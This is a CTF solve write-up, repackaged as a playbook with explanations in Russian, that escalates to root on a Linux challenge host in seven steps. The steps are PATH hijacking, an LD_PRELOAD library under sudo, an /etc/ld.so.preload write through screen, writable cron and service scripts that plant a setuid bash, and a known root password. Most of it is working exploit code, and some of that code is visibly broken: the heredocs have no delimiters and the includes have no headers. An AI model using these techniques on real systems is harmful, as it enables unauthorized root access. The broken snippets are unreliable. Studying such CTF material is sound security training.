# Sector-B7 Solve

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3EDCF21CBF178DAD`
> Repository: bysmaks/OzonCTF-2026
> Original path: misc/sector-b7/solve/README.md
> Source: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/misc/sector-b7/solve/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** OzonCTF 2026
**Difficulty:** 

## Description

/usr/local/bin/update-check — setuid-бинарь, который запускает внешнюю утилиту по короткому имени. PATH управляем — подкладываем свою.

## Concept

/usr/local/bin/update-check — setuid-бинарь, который запускает внешнюю утилиту по короткому имени. PATH управляем — подкладываем свою.

## Objective

Reproduce the documented solution for Sector-B7 Solve and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Уровень 9.1 — setuid без `secure_path
- Уровень 9.2 — sudo + `LD_PRELOAD
- Уровень 9.3 — гонка `/etc/ld.so.preload` через `screen
- Уровень 9.4 — мирозаписываемый cron-скрипт

## Phases

### analysis: Уровень 9.1 — setuid без `secure_path`

/usr/local/bin/update-check — setuid-бинарь, который запускает внешнюю утилиту по короткому имени. PATH управляем — подкладываем свою.

```bash
cat >/tmp/id <<'EOF'
#!/bin/sh
/bin/sh -p
EOF
chmod +x /tmp/id
PATH=/tmp:$PATH /usr/local/bin/update-check
```

### privilege_escalation: Уровень 9.2 — sudo + `LD_PRELOAD`

В sudoers разрешён запуск /opt/process_logs.sh без пароля, а env_keep содержит LD_PRELOAD.

```bash
cat >/tmp/l2.c 
#include 
__attribute__((constructor))
static void init(void) {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF
gcc -shared -fPIC -o /tmp/l2.so /tmp/l2.c
sudo LD_PRELOAD=/tmp/l2.so /opt/process_logs.sh
```

### analysis: Уровень 9.3 — гонка `/etc/ld.so.preload` через `screen`

Через screen -L можно записать в произвольный файл от имени root, если файл-лог открывается с правами текущего пользователя, но имя указано в /etc. Подкладываем ld.so.preload, который указывает на библиотеку с suid-bootstrap-логикой.

```bash
cat >/tmp/libhax.c 
#include 
#include 
#include 
__attribute__((constructor))
static void init(void) {
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);
    unlink("/etc/ld.so.preload");
}
EOF
gcc -fPIC -shared -o /tmp/libhax.so /tmp/libhax.c

cat >/tmp/rootshell.c 
int main(void) {
    setuid(0);
    setgid(0);
    execl("/bin/bash", "bash", "-p", NULL);
}
EOF
gcc -o /tmp/rootshell /tmp/rootshell.c

cd /etc
umask 000
screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
screen -ls >/dev/null 2>&1 || true
/tmp/rootshell
```

### analysis: Уровень 9.4 — мирозаписываемый cron-скрипт

/usr/local/bin/daily_report.sh запускается cron-ом от root и доступен на запись. Перезаписываем, ждём тика, забираем suid-bash.

```bash
printf '#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod u+s /tmp/rootbash\n' > /usr/local/bin/daily_report.sh
chmod 777 /usr/local/bin/daily_report.sh
sleep 70
/tmp/rootbash -p
```

### privilege_escalation: Уровень 9.5 — `PATH`-инъекция в sudo-обёртку

/usr/local/bin/run_backup (sudo NOPASSWD) внутри вызывает backup по короткому имени. Подсовываем свой через PATH.

```bash
cat >/tmp/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
EOF
chmod +x /tmp/backup
PATH=/tmp:$PATH /usr/local/bin/run_backup
/tmp/rootbash -p
```

### privilege_escalation: Уровень 9.6 — мирозаписываемый сервис под sudo

/opt/myservice/run.sh подхватывается sudo-обёрткой /usr/local/bin/run_myservice и тоже доступен на запись.

```bash
cat >/opt/myservice/run.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod u+s /tmp/rootbash
EOF
sudo /usr/local/bin/run_myservice
/tmp/rootbash -p
```

### analysis: Уровень 9.7 — забытый бэкдор-пароль

В системе остался известный пароль root.

```bash
su - root
# password:
<REDACTED_SECRET>
```

## Source

- Repository: `bysmaks/OzonCTF-2026`
- Path: `misc/sector-b7/solve/README.md`
- Commit: `22aac9853fdfd7b15458e4305df45b106a5b70d4`
- URL: https://github.com/bysmaks/OzonCTF-2026/blob/22aac9853fdfd7b15458e4305df45b106a5b70d4/misc/sector-b7/solve/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
